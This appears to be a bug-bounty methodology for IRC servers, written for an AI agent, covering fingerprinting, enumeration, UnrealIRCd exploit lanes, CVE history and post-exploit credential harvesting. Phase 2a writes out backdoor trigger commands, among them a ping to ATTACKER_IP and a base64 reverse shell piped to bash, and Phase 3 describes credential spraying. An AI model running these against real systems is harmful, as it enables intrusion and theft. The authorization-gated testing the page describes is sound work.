---
technology: "IRC"
kind: bug-bounty-methodology
audience: ai-agent
family: network-services
version: 1.1
source: "field-grounded IRC attack chain + upstream advisories (UnrealIRCd, InspIRCd, ngIRCd, Anope); enrichment refresh 2026-12-03"
last-refresh: 2026-12-03
provenance: "field-grounded (the evidence pool's only IRC attack chain: irssi -c target --port 8067 -> 'Unreal 3.2.8.1' banner -> CVE-2010-2075 backdoor via msf unreal_ircd_3281_backdoor and manual 'AB;' netcat payloads -> shell as ircd user -> steg password in daemon-user homedir -> SSH reuse) + upstream-verified (NVD CVE-2010-2075; official UnrealIRCd advisory unrealsecadvisory.20100612.txt — md5 bad 752e46f2d873c1679fa99de3f52a274d / good 7b741e94e867c0a7370553fd01506c66, grep DEBUG3_DOLOG_SYSTEM include/struct.h check, Windows-binaries/CVS-unaffected scope; RFC 2812 registration/numerics). Area probe: no other ircd variant has field evidence -> no variant page (per gate). Thin unit, upstream-heavy by design. Companion overview: [[irc|IRC]]. Phase 4b additions (2026-11-13): rewritten from HackTricks (hacktricks/src/network-services-pentesting/pentesting-irc.md), CC BY-NC 4.0, accessed 2026-11-13 — nmap IRC NSE script names (irc-botnet-channels / irc-info / irc-unrealircd-backdoor) verified against the nmap repo; HT's ngIRCd 'wealllikedebian' sample-config password NOT carried: its cited source (sources.debian.org ngircd 0.10.0-1.1) is not archived there and the reference URL is dead. Enrichment refresh (2026-12-03): expanded to the fastapi-bug-bounty standard (decision points, expected outputs, evidence-at-each-step, config VULNERABLE/SECURE pairs, noise/scope discipline, falsifiable coverage closeout, References). Added the current-year UnrealIRCd 6.x lane — CVE-2026-114713 (labeled-response IRCv3 'label' message-tag injection, CWE-140, CVSS 8.6, CISA KEV 2026-11-13, fixed 6.2.7.1 / hot-patch bundle-20261107) verified against the UnrealIRCd 6.2.7.1 release reporting and third-party technical write-ups; InspIRCd advisories 2024-01 (fixed 4.0.1) and 2025-01 ({fmt} unhandled exception, fixed 4.7.0); ngIRCd legacy DoS set; Anope CVE-2024-30187 (suspended-account password reset, fixed 2.0.15) and the 2026-11-23 Anope 2.0.21/2.1.28 security releases; Atheme CVE-2022-24976 (InspIRCd challenge-response auth bypass, fixed 7.2.12). CVEs older than ~1 year kept to one line of context per the brief."
---

# IRC bug bounty methodology

Target model: an ircd listener (conventional 6667/6697, custom ports common — always banner-grab
every unexplained TCP port), plaintext registration, no auth required to enumerate. Daemon family
decides the exploit lane; the enumeration core is identical everywhere. Authorization assumed;
everything in Phases 0-1 and all raw-session enumeration is passive/read-only — the RCE lanes
(Phase 2) are the only state-changing steps and are gated explicitly below.

The single most productive sentence here: **the version string is the entire triage.** A client
registers in two lines and the daemon answers questions for free (Phases 0-1); what you *do* with
that answer is decided by the banner — "Unreal 3.2.8.1" routes to the mirror-tarball backdoor,
"UnrealIRCd-6.*" below 6.2.7.1 routes to the current-year label-tag injection, any other
daemon/version routes to that family's advisory history. Enumeration is Info/Low; the money is in
matching a version to a live technique and in the credential-reuse harvest after a shell.

## Where the money is (triage priority)

| Priority | Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|---|
| 1 | UnrealIRCd 3.2.8.1 backdoor (CVE-2010-2075) | banner "Unreal 3.2.8.1" (mirror-served tarball builds only) | yes | RCE as ircd user — Critical |
| 2 | UnrealIRCd 6.x labeled-response label injection (CVE-2026-114713) | banner "UnrealIRCd-6.*" < 6.2.7.1 on a **linked** network (≥2 servers) | yes | Server-authority command injection (KILL/GLINE) — Critical |
| 3 | Daemon config/bot credential files | post-exploit on the ircd host | n/a (post) | S2S + oper + NickServ passwords -> reuse — High |
| 4 | Cleartext 6667 interception | on-path position | n/a (on-path) | Wholesale credential/session read — High |
| 5 | Services auth bypass / takeover (Anope, Atheme family CVEs) | services linked + matching version | yes | Account takeover / oper escalation — High |
| 6 | IP/host disclosure where cloaking is promised (USERHOST/USERIP, daemon CVEs) | daemon honors the leak | yes | Deanonymization — Low/Medium (program-dependent) |
| 7 | User/network enum (LUSERS, WHOIS, 433 loop) | any ircd | yes | Live users, hostmasks, idle times — Low |
| 8 | Channel enumeration (LIST) | any ircd | yes | Channel names + topics: org/project recon — Info/Low |
| 9 | Version/banner fingerprint | any ircd | yes | Routes to every row above — Info |

Phase 0 fingerprints; Phase 1 enumerates; Phase 2 is where payouts come from (version-gated RCE);
Phase 3 is the post-exploit credential harvest; Phases 4b onward round out protocol coverage. Work
them in order on a fresh target, and never skip the banner — rows 1, 2, 5, and 6 all gate on it.

## Phase 0 — Find and fingerprint

Goal: confirm an ircd is listening, recover the daemon-family-and-version string, and capture the
connect numerics verbatim as your diff baseline. Everything here is a single connection; nothing is
state-changing.

```bash
nmap -p 6667,6697,6666,6660-6669,7000,8067 -sV 198.51.100.20
# ircd found on a custom port? banner-grab everything unexplained:
nc -n 198.51.100.20 8067        # many ircds print a banner/version line on connect
irssi -c 198.51.100.20 --port 8067   # full client; version shown in the status window
```

Expected output of `-sV` against an ircd — the service line carries the family and version:

```
6667/tcp open  irc  UnrealIRCd            # often no version until registration
8067/tcp open  irc  UnrealIRCd (Admin ... )
# or:  InspIRCd   |  ngircd   |  ircd-hybrid / charybdis / solanum   |  ergo
```

Decision point — read the family, then branch:

- **"Unreal 3.2.8.1"** (exactly) → Phase 2a (mirror-tarball backdoor). The string is the whole
  triage step; write it down before touching exploits.
- **"UnrealIRCd-6.*"** with minor/patch **below 6.2.7.1** → Phase 2b (labeled-response injection),
  but only if the network is linked (≥2 servers; confirm with `LINKS` in Phase 1).
- **Any other daemon/version** → the CVE quick table below; verify the exact version against the
  vendor advisory before claiming exploitability.
- **No version in the banner** → register (Phase 1) and send `VERSION`; UnrealIRCd and most daemons
  answer `351` with the full build string even when the connect banner withholds it.

Observed chain: connecting with irssi printed the server version "Unreal 3.2.8.1". In irssi the
connect numerics and the version are visible immediately; CTCP `/quote VERSION` works too. On a raw
socket, the Shodan/fingerprint tell is the greeting fragment `looking up your hostname` /
`*** Looking up your hostname...` that most ircds emit before registration completes.

**Evidence to capture (Phase 0):** the raw connect banner and the `351` VERSION reply verbatim
(these are your family + version proof), the port the daemon answered on, and whether 6697/TLS was
offered. For a version-gated CVE claim later, the exact build string is the load-bearing evidence —
do not paraphrase "Unreal 6" when the report hinges on "< 6.2.7.1".

## Phase 1 — Registration oracle and enumeration

RFC 2812 registration is two lines, then the server answers questions for free:

```bash
printf 'NICK probe1\r\nUSER probe 0 * :probe\r\n' | nc -n 198.51.100.20 8067
# watch numerics: 001 welcome · 005 capabilities · 251 user counts · 433 nick in use
# then enumerate:
#   LIST          -> every non-secret channel + topic  (322 lines)
#   LUSERS        -> network user/service/server counts
#   WHOIS <nick>  -> hostmask, real name, idle, channels
#   ADMIN / MOTD  -> admin contact, message of the day (often internal info)
```

Expected numerics (this is the free pre-auth oracle — each line is recon, and divergence from RFC
2812 is itself a fingerprint):

```
:irc.example.com 001 probe1 :Welcome to the Example IRC Network probe1!probe@198.51.100.42
:irc.example.com 005 probe1 CHANTYPES=# ... NETWORK=Example ... :are supported by this server
:irc.example.com 251 probe1 :There are 42 users and 3 invisible on 2 servers   # -> 2 servers!
:irc.example.com 322 probe1 #ops 7 :deploy + incident channel — internal         # LIST line
:irc.example.com 352 probe1 #ops user host irc.example.com nick H@ :0 realname    # WHO line
:irc.example.com 433 * probe1 :Nickname is already in use                         # collision = live
```

Decision points off the numerics:

- **`251` says "on N servers" with N ≥ 2** → the network is *linked*. That is the precondition for
  CVE-2026-114713 (Phase 2b); confirm the map with `LINKS`. A single-server network removes the
  server-authority path of that bug entirely.
- **`005` (RPL_ISUPPORT)** advertises `NETWORK=`, cloaking tokens (`CLOAKING`/`HOSTHIDING`), and
  `CHANMODES` — note a promised cloak here; a later IP leak (Phase 4b) is only a finding *because*
  the server advertised cloaking.
- **`433` on a guessed nick** means that identity is connected now (or registered with services);
  it is the live-user oracle.

Playbook: `LIST` first (topics name projects and teams), `LUSERS` for scale, `LINKS` for the server
map (and the linked-vs-standalone decision), then a *small, targeted* nick-collision loop (`433`
responses) over a curated name list to establish which identities are live right now. This is Low on
its own; it is the recon feed for phishing/credential findings.

**Evidence to capture (Phase 1):** the `001`/`005` block (network name + capabilities), the `251`
server count (your linked/standalone determination), the full `322` LIST dump (channel+topic
inventory is the reportable impact), and any `WHOIS`/`352` line showing a real hostmask where the
network claims cloaking. Report the recovered inventory, not a "the server responded" screenshot.

## Phase 2 — Version-gated RCE lanes (state-changing — gate explicitly)

This is the money phase. Both lanes below are state-changing (they execute commands on or through
the target), so they are gated: run the harmless proof first, confirm authorization for a shell or
server-authority action before escalating, and send single requests, never loops.

### Phase 2a — UnrealIRCd 3.2.8.1 backdoor (CVE-2010-2075) — verified upstream

**Precondition:** banner exactly "Unreal 3.2.8.1". Scope facts (official advisory + NVD): the trojan
was in the mirror-served source tarball from November 2009 through June 2010, in the
DEBUG3_DOLOG_SYSTEM macro; commands prefixed `AB;` execute as the ircd user, "regardless of any user
restrictions (so even if you have passworded server...)". Precompiled Windows binaries and CVS builds
were NOT affected; 3.2.8 and earlier were NOT affected — so the version string is the *trigger to
test*, never proof of a backdoored build. On-box verification (post-exploit, to confirm the build
lineage for the report): `grep DEBUG3_DOLOG_SYSTEM include/struct.h` outputs two lines on a
backdoored build; backdoored tarball md5 752e46f2d873c1679fa99de3f52a274d vs clean
7b741e94e867c0a7370553fd01506c66.

```bash
# STEP 1 — harmless proof first (authorized): command output returns inline, or a canary ping lands:
echo 'AB; ping -c2 ATTACKER_IP' | nc -n 198.51.100.20 65534
#   secure/patched build -> no output, the AB; line is treated as junk and ignored
#   backdoored build      -> two ICMP echoes arrive at ATTACKER_IP, or `id` output returns inline

# STEP 2 — shell, only after the proof confirms and a shell is in scope (observed form,
# base64-wrapped reverse shell so the payload survives the line parser):
echo "AB; echo <base64-of-reverse-shell-one-liner> | base64 -d | bash" | nc -n 198.51.100.20 65534
```

Decision point: **every listening ircd port answers the trigger, not just the IRC port.** One
observed deployment exposed IRC on 8067 and the backdoor answered on 65534 — so replay the harmless
`AB; id` across the full port list from Phase 0 before concluding the build is clean. Metasploit
ships this as `exploit/unix/irc/unreal_ircd_3281_backdoor`; the manual netcat form above keeps the
evidence single-request and auditable.

**Evidence to capture:** the exact banner, the harmless-proof request and its inline/canary response
(the minimal RCE PoC — `id` output or the ICMP capture), and the port that answered. Do not drop a
reverse shell for the write-up when `AB; id` already proves code execution.

### Phase 2b — UnrealIRCd 6.x labeled-response label injection (CVE-2026-114713) — current-year, exploited in the wild

**Precondition:** banner "UnrealIRCd-6.*" below **6.2.7.1** (6.0.0–6.2.7 affected; UnrealIRCd 5.x is
EOL and also affected) **and** a linked network (Phase 1 `251`/`LINKS` showed ≥2 servers). CISA added
this to its KEV catalog on 2026-11-13 after active exploitation; CVSS 8.6 (High), CWE-140.

Mechanism (verified against the 6.2.7.1 release reporting and third-party analysis): the
`labeled-response` module — loaded by the default `modules.default.conf` — echoes the client-supplied
IRCv3 `label` message tag back into its replies without escaping the delimiters that separate tags,
parameters, and lines. Validation checks only that the label is non-empty, that the client has the
capability, and that it is ≤64 bytes. A label containing a space, semicolon, backslash, or CR/LF
splits the echoed reply into extra tags/parameters or a whole second IRC line, which the **peer
server** then parses as a server-to-server command arriving over a trusted link — so an ordinary user
with no account or oper status injects commands (e.g. `KILL`, `GLINE`) that run with *server*
authority across the link. A single standalone server does not relay to a peer, which is why the
linked-network precondition is load-bearing.

```bash
# Verification is the fingerprint, not a destructive injection. First confirm the version + that the
# labeled-response cap is advertised (CAP LS lists draft/labeled-response or labeled-response):
printf 'CAP LS 302\r\nNICK probe1\r\nUSER probe 0 * :probe\r\n' | nc -n 198.51.100.20 6667
#   -> CAP * LS :... labeled-response ... server-time ...   (capability present)
#   -> 351 VERSION line shows UnrealIRCd-6.x                 (version < 6.2.7.1 = in range)
```

Decision point / scope discipline: this is a server-authority injection against a *production chat
network*, and a real injected `KILL`/`GLINE` disrupts live users — treat the PoC as
authorization-gated and minimal. The non-destructive proof is to send a benign label carrying a
delimiter inside a `labeled-response`-tagged request and observe the reply framing split (the tag
reflected unescaped is the vulnerability; you do not need to fire a privileged S2S command to
demonstrate it). On-box, the patched/unpatched state is unambiguous:
`./unrealircd module-status | grep labeled-response` shows `labeled-response 6.2.7.1` or
`...-hot-patch-bundle-20261107` when fixed. Fix: upgrade to 6.2.7.1 or apply `bundle-20261107`;
for EOL 5.x, `blacklist-module "labeled-response";` on every server + restart (a rehash is not
enough).

**Evidence to capture:** the `351` version line proving < 6.2.7.1, the `CAP LS` line proving the
module is loaded, the `251`/`LINKS` output proving ≥2 linked servers, and the single benign-label
request plus the reply showing the unescaped delimiter reflected into the framing. Report the
injection primitive and the linked-network precondition; do not execute a disruptive S2S command to
"prove" it harder.

### Other daemons / version strings

Non-UnrealIRCd banners: pivot to the daemon family's own advisory history — see the CVE quick table
below (InspIRCd remote-crash advisories, ngIRCd legacy DoS set, Ergo/solanum) and to module/services
bugs (Anope/Atheme). No field evidence for those lanes here, so verify the exact version against the
vendor advisory before claiming exploitability, and prefer a non-destructive version/behavior proof
over a crash PoC on a production network.

## Phase 3 — Post-exploit on the ircd host

You land as the daemon user (`ircd`/`irc`). Priorities, in order:

1. **Daemon config**: ircd.conf / unrealircd.conf / links.conf / opers.conf — S2S link passwords
   (reused on other daemons in the network), oper blocks (hashed but crackable), listen blocks
   (more ports/services you missed).
2. **Bot and services configs** in the daemon/user home dirs — bot auth (NickServ) passwords,
   service API keys, webhooks; classic plaintext jackpot, all spray candidates on SSH/elsewhere.
3. **The daemon user's filesystem generally** — observed: the flag path ran through
   `/home/<otheruser>/Documents/.backup` holding a steg password that later unlocked an image
   password; daemon users often read more than they should.
4. **Credential reuse outward**: every password found -> SSH/user spray across the box and fleet
   (observed chain ended exactly there: cracked password -> SSH as the human user).

**Evidence to capture (Phase 3):** the config path and the specific secret-bearing block (redact
the secret value in the report body; keep the cleartext only in your private evidence store), and
for every reused credential a per-destination finding with the source file named. Exfiltrate only
what the proof needs, and clean up any test artifacts.

### Config code pairs — the failure modes you are mining for

IRC's "code-level" bugs live in the daemon config, not application source. These are the exact
shapes the Phase 3 harvest turns up and the remediation to cite in a report.

```conf
# VULNERABLE (UnrealIRCd 6 style) — plaintext S2S link password, reused network-wide;
# an oper block with an unhashed password; a listener with no TLS.
link hub.example.com {
    password "s3cr3t-link-pw";          # cleartext, and identical on every server -> one leak = whole mesh
}
oper admin {
    password "letmein";                  # unhashed; crackable in seconds if the file leaks
    operclass netadmin;
}
listen { ip *; port 6667; };             # plaintext only — credentials cross the wire in the clear

# SECURE — spkifp (certificate-fingerprint) link auth, argon2 oper hash, TLS listener
link hub.example.com {
    verify-certificate yes;              # authenticate the peer by cert, not a shared secret
    password "<spkifp:...>" { spkifp; }  # or a per-link unique secret, never reused
}
oper admin {
    password "$argon2id$..." { argon2; } # hashed with a modern KDF; set-only, not readable back
    operclass netadmin;
}
listen { ip *; port 6697; options { tls; }; };
```

```conf
# VULNERABLE (bot config in the daemon user's home) — NickServ + API secret in cleartext
set nick-password "hunter2"             # sprays on SSH/other services
set webhook "https://ci.example.com/hook?token=AKIA...plaintext..."

# SECURE — secrets out of the repo/home dir, injected from a secret store, scoped + rotatable
set nick-password "${IRC_BOT_NICK_PW}"  # env-injected at start, never committed
# webhook token stored in the platform secret manager, rotated, least-privilege
```

Mass-reuse is the amplifier: a single `password` value shared across `link` blocks means one
compromised server hands you the entire mesh. Report the reuse, not just the one file.

## Phase 4b — Raw-session protocol battery (upstream additions, 2026-11-13)

**Keepalive first**: after NICK/USER, a server that sends `PING :<token>` expects
`PONG :<token>` back or drops you — scripted raw sessions must answer it before any
enumeration output arrives. Networks may also gate registration behind a `PASS` line
(RFC 2812 allows it; SASL and reverse-DNS behavior are per-daemon configuration).

Once registered, the commands that round out Phase 1's set (availability is
daemon-dependent — treat errors as capability mapping, not failures):

```
VERSION            # daemon and version string (belt-and-braces beside the banner)
INFO / ADMIN       # server metadata, admin contact
LINKS              # server-to-server links visible to this server — network map
HELPOP USERCMDS / HELPOP OPERCMDS   # ircd-specific: lists user/operator commands
OPERATOR CAPA      # capability listing where supported
USERS / TIME       # connection counts; server clock (TS mismatch = finding feed)
STATS a            # link statistics — operator-gated: an error here maps the privilege line
NAMES <channel>    # membership per channel without joining
USERHOST <nick> / USERIP <nick>     # hostmask / IP disclosure where enabled
```

`OPER <username> <password>` is the operator-credential oracle: it is the one command
that takes a credential pair pre-session, so a small targeted wordlist against it (with
authorization) tests the oper blocks Phase 3 later mines — expect lockup-free but logged
responses. USERHOST/USERIP replies leak client IPs on daemons that honor them — that is
a finding in its own right when the network promises cloaking.

**TLS ports**: `openssl s_client -connect <host>:6697 -quiet` gives the same raw-session
work over TLS (cert details free with it). **nmap's IRC trio** for discovery sweeps:
irc-info (banner/version and settings), irc-botnet-channels (channel reconnaissance),
irc-unrealircd-backdoor (the Phase 2 check, scripted). **Shodan**: the greeting fragment
`looking up your hostname` fingerprints ircd banners.

## Noise and scope discipline — what NOT to do at volume

IRC targets are usually *live chat networks with real users*, which changes the abuse calculus:

- **No nick-collision floods.** The `433` oracle is a *small, curated* name list, not a dictionary
  sweep — mass NICK churn is indistinguishable from a flood attack and trips the daemon's connection
  throttles and flood protection (and your source IP's K-line). A handful of targeted names is the
  technique; thousands is noise that burns the engagement.
- **The DoS/crash CVEs are landmines, not PoCs.** Most non-Unreal daemon CVEs below are
  remote-crash/assertion-failure bugs (ngIRCd KICK/PART/JOIN, InspIRCd {fmt} exception). Crashing a
  production ircd drops every connected user — demonstrate these with a *version match* and the
  advisory, not by actually crashing the daemon, unless a crash PoC is explicitly authorized and the
  instance is non-production.
- **CVE-2026-114713 is a server-authority injection against live users** — the benign-label framing
  proof is the demonstration; a real `KILL`/`GLINE` injection disrupts the network and is out of
  bounds without explicit sign-off.
- **One connection, not a botnet.** Open a single session, register once, enumerate, disconnect
  cleanly (`QUIT`). Parallel connections look like a clone/flood bot.
- **`OPER` brute force is logged and lockup-free but still abuse at volume.** A small, targeted
  wordlist against a specific oper block (with authorization) tests the credential; a rockyou sweep
  against `OPER` is a credential-stuffing attack that every operator will see in the logs.
- **On-path capture is passive** — observe the authorized segment; never inject into live sessions.

## CVE quick table (verified)

Current-year advisories that define a live technique, plus a one-line pointer to the legacy classics.
Verify the exact version against the vendor advisory before claiming exploitability — a banner alone
rarely proves build lineage (see Phase 2a).

| Daemon / component | CVE | Problem (attacker view) | Fixed |
|---|---|---|---|
| UnrealIRCd 6.0.0–6.2.7 (and EOL 5.x) | CVE-2026-114713 | **labeled-response** echoes the IRCv3 `label` tag unescaped (CWE-140) → ordinary user injects CR/LF/`;`/space to forge server-to-server commands (`KILL`/`GLINE`) with server authority on a **linked** network; CVSS 8.6; **CISA KEV 2026-11-13, exploited in the wild** | 6.2.7.1 / hot-patch bundle-20261107; 5.x: blacklist the module + restart |
| UnrealIRCd 6.2.7.1 release | (bundle, 2026-11-07) | the same release fixed eight further issues — crashes, hangs, DoS, and **two IP-address leaks** that can deanonymize users where cloaking is promised | 6.2.7.1 |
| InspIRCd < 4.7.0 | advisory 2025-01 | unhandled exception from the `{fmt}` library → remote crash (DoS); per the advisory the trigger needs a specific operator/connect-class config, so not all deployments are affected | 4.7.0 |
| InspIRCd < 4.0.1 | advisory 2024-01 | remote crash via a bug in the spanning-tree/chanhistory path; mitigation is unloading `spanningtree` (or `chanhistory`) | 4.0.1 |
| Anope < 2.0.15 | CVE-2024-30187 | password reset is not blocked on a **suspended** account → suspended-account auth bypass/takeover; CVSS 5.3 | 2.0.15 |
| Anope (2026-11-23 releases) | 2.0.21 / 2.1.28 | security releases fixing 10+ issues — crashes, hangs, account takeover, and command injection "under certain conditions" (maintainer analogizes it to the UnrealIRCd label bug); per-CVE detail in the release notes | 2.0.21 / 2.1.28 |
| Atheme < 7.2.12 | CVE-2022-24976 | with InspIRCd, ending the IRC handshake at a certain point in the challenge-response login bypasses authentication; CVSS 9.1 — *one line of legacy context* | 7.2.12 |
| UnrealIRCd 3.2.8.1 (mirror tarball) | CVE-2010-2075 | the Phase 2a backdoor — *legacy, one line* | 3.2.8.1 clean rebuild / upgrade |
| ngIRCd (20/20.1, 13/14, ≤0.10) | CVE-2013-1747 / -5580 / 2008-0285 / 2007-6062 | legacy remote-crash set (KICK of a non-member, NoticeAuth, crafted PART, empty JOIN) — *one line, DoS-only* | per-advisory upgrade |

The h-value row is CVE-2026-114713: it is the one lane here that is pre-auth, current-year, exploited
in the wild, and version-gated on a string you read for free in Phase 0.

## Reporting notes

- Title impact-first: "Pre-auth server-authority command injection on UnrealIRCd 6.2.6 via the
  labeled-response `label` tag (CVE-2026-114713)" beats "IRC server vulnerable".
- Enumeration (Phases 0-1): Info/Low with the recovered channel/user inventory as impact.
- CVE-2010-2075: Critical pre-auth RCE — include the version evidence, the `AB;` proof output,
  and note the distribution-scope caveat (only mirror-served 3.2.8.1 tarballs between Nov 2009
  and Jun 2010 were trojanized — version alone doesn't prove the target's build lineage).
- CVE-2026-114713: Critical pre-auth injection — include the `351` version line (< 6.2.7.1), the
  `CAP LS` line showing `labeled-response` loaded, the `251`/`LINKS` evidence of a linked network,
  and the benign-label framing proof. State the linked-network precondition explicitly, cite the
  CISA KEV listing, and recommend 6.2.7.1 / hot-patch bundle-20261107. Do **not** attach a real
  `KILL`/`GLINE` injection against live users.
- Credential reuse: report per-destination finding; the IRC-side file is the source.
- Remediation framing: retire or upgrade legacy ircds; patch to the fixed versions in the CVE table;
  move to TLS ports; cert-fingerprint (spkifp) link auth over shared passwords; hash oper blocks with
  a modern KDF; never run daemons from trojan-era tarballs; secrets out of bot configs.

## Appendix — Tool map

- **nmap** (`-sV`, full port range for custom ircd ports) — Phase 0.
- **nc / netcat** — banner grab, raw registration, `AB;` payload delivery — Phases 0-2.
- **irssi** (or weechat/hexchat) — client-grade registration and version read — Phases 0-1.
- **Metasploit** (exploit/unix/irc/unreal_ircd_3281_backdoor) — Phase 2 alternative.
- **hashcat / John** — oper-block and reused-credential cracking — Phase 3.
- Tools vault companions by name: nmap, netcat, irssi, metasploit, hashcat.

CVE index: CVE-2010-2075 (UnrealIRCd 3.2.8.1 mirror tarball trojan, DEBUG3_DOLOG_SYSTEM macro,
`AB;` command execution as ircd user — pre-auth, unlimited by user restrictions);
CVE-2026-114713 (UnrealIRCd 6.0.0–6.2.7 / EOL 5.x labeled-response IRCv3 `label`-tag injection,
CWE-140, pre-auth server-authority command injection on linked networks, CISA KEV, fixed 6.2.7.1).
Other daemon families: see the CVE quick table and verify per-target against vendor advisories.

## Coverage closeout — falsifiable claims

Know when you are done and be able to defend it. Frame coverage as claims you actively tried to
*disprove*: a claim you attacked hard and could not break is evidence; a checklist you ticked is not.
For each, record the method, the request, the result — and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| An ircd is reachable on an unexpected port | every port in the Phase 0 sweep returned a non-ircd banner or nothing |
| The daemon is a version with a live RCE lane | the `351`/banner build string is at or above the fixed version for its family (Phase 2) |
| The 3.2.8.1 build is actually backdoored | the harmless `AB; id` returns nothing on every listening port (Phase 2a) |
| The labeled-response label tag is injectable | `CAP LS` shows the module absent, or the version is ≥ 6.2.7.1, or `251`/`LINKS` shows a single standalone server (Phase 2b) |
| The network leaks real IPs where it promises cloaking | `WHOIS`/`USERHOST`/`USERIP` return only the cloaked host on every tested nick (Phase 1, 4b) |
| Operator access is reachable with a guessable credential | a small authorized `OPER` wordlist against the specific block is rejected (Phase 4b) |
| Services (Anope/Atheme) allow auth bypass/takeover | the version is at or above the fixed release and the suspended-account/handshake paths are blocked |
| Config secrets are reusable outward | no recovered `link`/`oper`/bot secret authenticates on SSH or any other in-scope service (Phase 3) |
| Credentials or sessions cross a boundary an attacker can read | the authorized on-path capture shows TLS (6697) on every segment, no plaintext 6667 (Phase 0/on-path) |

The one claim you can rarely close from outside: plaintext-on-the-wire when an upstream terminates
TLS and the ircd itself speaks cleartext on an internal segment. Name it as a deployment requirement
on the operator, not a property you fully verified.

## References

Primary advisories, specs, and the vendor pages actually consulted for this methodology.

- RFC 2812 — Internet Relay Chat: Client Protocol (registration, numerics) — https://www.rfc-editor.org/rfc/rfc2812
- RFC 1459 — Internet Relay Chat Protocol — https://www.rfc-editor.org/rfc/rfc1459
- IRCv3 `labeled-response` / message-tags specification — https://ircv3.net/specs/extensions/labeled-response
- NVD, CVE-2010-2075 (UnrealIRCd 3.2.8.1 backdoor) — https://nvd.nist.gov/vuln/detail/CVE-2010-2075
- NVD, CVE-2026-114713 (UnrealIRCd labeled-response label-tag injection) — https://nvd.nist.gov/vuln/detail/CVE-2026-114713
- CISA Known Exploited Vulnerabilities catalog (CVE-2026-114713 added 2026-11-13) — https://www.cisa.gov/known-exploited-vulnerabilities-catalog
- UnrealIRCd — official site / forums (6.2.7.1 release, hot-patch bundle-20261107) — https://www.unrealircd.org/
- InspIRCd Security Advisory 2025-01 ({fmt} unhandled exception, fixed 4.7.0) — https://docs.inspircd.org/security/2025-01/
- InspIRCd Security Advisory 2024-01 (remote crash, fixed 4.0.1) — https://docs.inspircd.org/security/2024-01/
- Ubuntu USN-7405-1, InspIRCd vulnerabilities (CVE-2016-7142, CVE-2019-20917, CVE-2020-25269) — https://ubuntu.com/security/notices/USN-7405-1
- NVD, CVE-2024-30187 (Anope suspended-account password reset, fixed 2.0.15) — https://nvd.nist.gov/vuln/detail/CVE-2024-30187
- Anope project — security releases (2.0.21 / 2.1.28, 2026-11-23) — https://www.anope.org/
- NVD, CVE-2022-24976 (Atheme + InspIRCd challenge-response auth bypass, fixed 7.2.12) — https://nvd.nist.gov/vuln/detail/CVE-2022-24976
- NVD, CVE-2013-1747 (ngIRCd KICK non-member assertion crash) — https://nvd.nist.gov/vuln/detail/CVE-2013-1747
- nmap NSE — irc-info, irc-botnet-channels, irc-unrealircd-backdoor — https://nmap.org/nsedoc/scripts/
